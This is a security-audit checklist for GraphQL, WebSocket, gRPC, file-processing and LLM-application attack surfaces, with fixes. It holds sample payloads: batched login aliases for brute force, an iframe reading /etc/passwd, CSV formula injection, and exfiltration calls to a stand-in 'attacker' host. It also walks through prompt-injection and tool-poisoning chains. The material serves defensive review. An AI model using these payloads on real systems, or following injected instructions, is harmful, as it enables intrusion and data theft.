# Specialized Surfaces: GraphQL, WebSockets, gRPC, File Processing, LLM/AI Features

## GraphQL

- **Introspection** enabled in production gives a full schema map (a hardening issue, not critical alone). Even when it's disabled, field suggestions ("Did you mean…") leak the schema (Clairvoyance).
- **Authorization per resolver**: the usual bug is that the top-level query checks auth but nested resolvers don't (`user { orders { paymentMethod } }`, `node(id:)` global object lookup). Check every type's field resolvers, not just root queries and mutations.
- **Batching & aliasing**: `[{query},{query}…]` or `a1: login(...) a2: login(...)` bypass rate limits (brute force OTPs/passwords in one request).
- **DoS**: no depth/complexity/cost limits → deeply nested cyclic queries; large `first:` values.
- **Injection**: resolvers building SQL/NoSQL from arguments, same as REST.
- **CSRF**: GraphQL over GET, or POST accepting `application/x-www-form-urlencoded`/`text/plain` with cookie auth.
- Mutations exposing mass assignment via input types (`updateUser(input: {role: ADMIN})`).
- Tools: graphql-cop, InQL, clairvoyance.

## WebSockets / Socket.IO / SSE

- Handshake authentication: is the token/cookie checked on connect, and is authorization re-checked per message and per channel/room? (Joining `room:org_123` for another org is the classic bug.)
- Cross-Site WebSocket Hijacking: cookie-authenticated WS without an `Origin` check lets an attacker's page open the socket as the victim.
- Messages fed into DB queries/commands/HTML without validation; broadcast of sensitive events to all clients.
- No message size/rate limits.

## gRPC / Protobuf / tRPC

- Server reflection enabled in prod; internal-only services reachable from the internet; missing per-method auth interceptors; `grpc-gateway` exposing methods over HTTP without auth; tRPC procedures using `publicProcedure` for sensitive operations.

## File processing pipelines

- Image/video/document converters (ImageMagick, GraphicsMagick, ffmpeg, LibreOffice, Ghostscript, ExifTool, pdf.js, wkhtmltopdf, Puppeteer) on user files: known RCE/SSRF/file-read CVEs (ImageTragick, ffmpeg HLS SSRF, Ghostscript sandbox escapes, HTML→PDF SSRF/file read via `<iframe src=file:///etc/passwd>`). Check versions and whether processing is sandboxed.
- CSV/formula injection in exports (`=HYPERLINK(...)`, `=cmd|...`): prefix cells that start with `= + - @` with a `'`.
- XML-based formats (DOCX/XLSX/SVG) → XXE.
- Archive bombs, polyglots, metadata leaks (EXIF GPS in uploaded photos served publicly).

## LLM / AI application security (OWASP Top 10 for LLM Applications 2025)

Apply when the app calls an LLM, uses RAG, or exposes agents/tools.
- **Prompt injection (LLM01)**: untrusted content (user input, retrieved docs, web pages, emails, file contents, tool outputs) placed in the prompt can override instructions. It can't be fully prevented, so the real question is **what can the model do once injected?**
- **Excessive agency (LLM06)**: tools with broad permissions (send email, run SQL, shell, HTTP fetch, file write), no human confirmation for destructive actions, tools running with service credentials rather than the end user's. The classic chain: injected doc → model calls `http_fetch("https://attacker/?q=" + secrets)`.
- **Insecure output handling (LLM05)**: model output rendered as HTML/Markdown (XSS, data exfiltration through markdown images `![](https://attacker/?d=...)`), executed as code/SQL/shell, or used in URLs/file paths without validation.
- **Sensitive information disclosure (LLM02)**: secrets or other users' data in system prompts, RAG indexes without per-user access filtering (tenant A's docs retrieved for tenant B), conversation logs retention.
- **System prompt leakage (LLM07)**: treat system prompts as public; no secrets or authorization logic in them.
- **Vector/embedding weaknesses (LLM08)**: poisoned documents in shared indexes, missing ACLs on retrieval.
- **Unbounded consumption (LLM10)**: no per-user token/cost limits, giving denial-of-wallet.
- **Supply chain (LLM03)**: loading models with `pickle`/`torch.load` without `weights_only`, `trust_remote_code=True` from untrusted HF repos.
- MCP servers/agent tools: tool descriptions from untrusted servers (tool poisoning), over-broad OAuth scopes, missing authorization on MCP HTTP endpoints, command injection in tool implementations.

**Fix patterns**: least-privilege tools scoped to the calling user, allowlisted egress, human-in-the-loop for side effects, output encoding/sanitization, rendering markdown without remote images, per-tenant retrieval filters, rate and cost limits, and treating all model output as untrusted input.
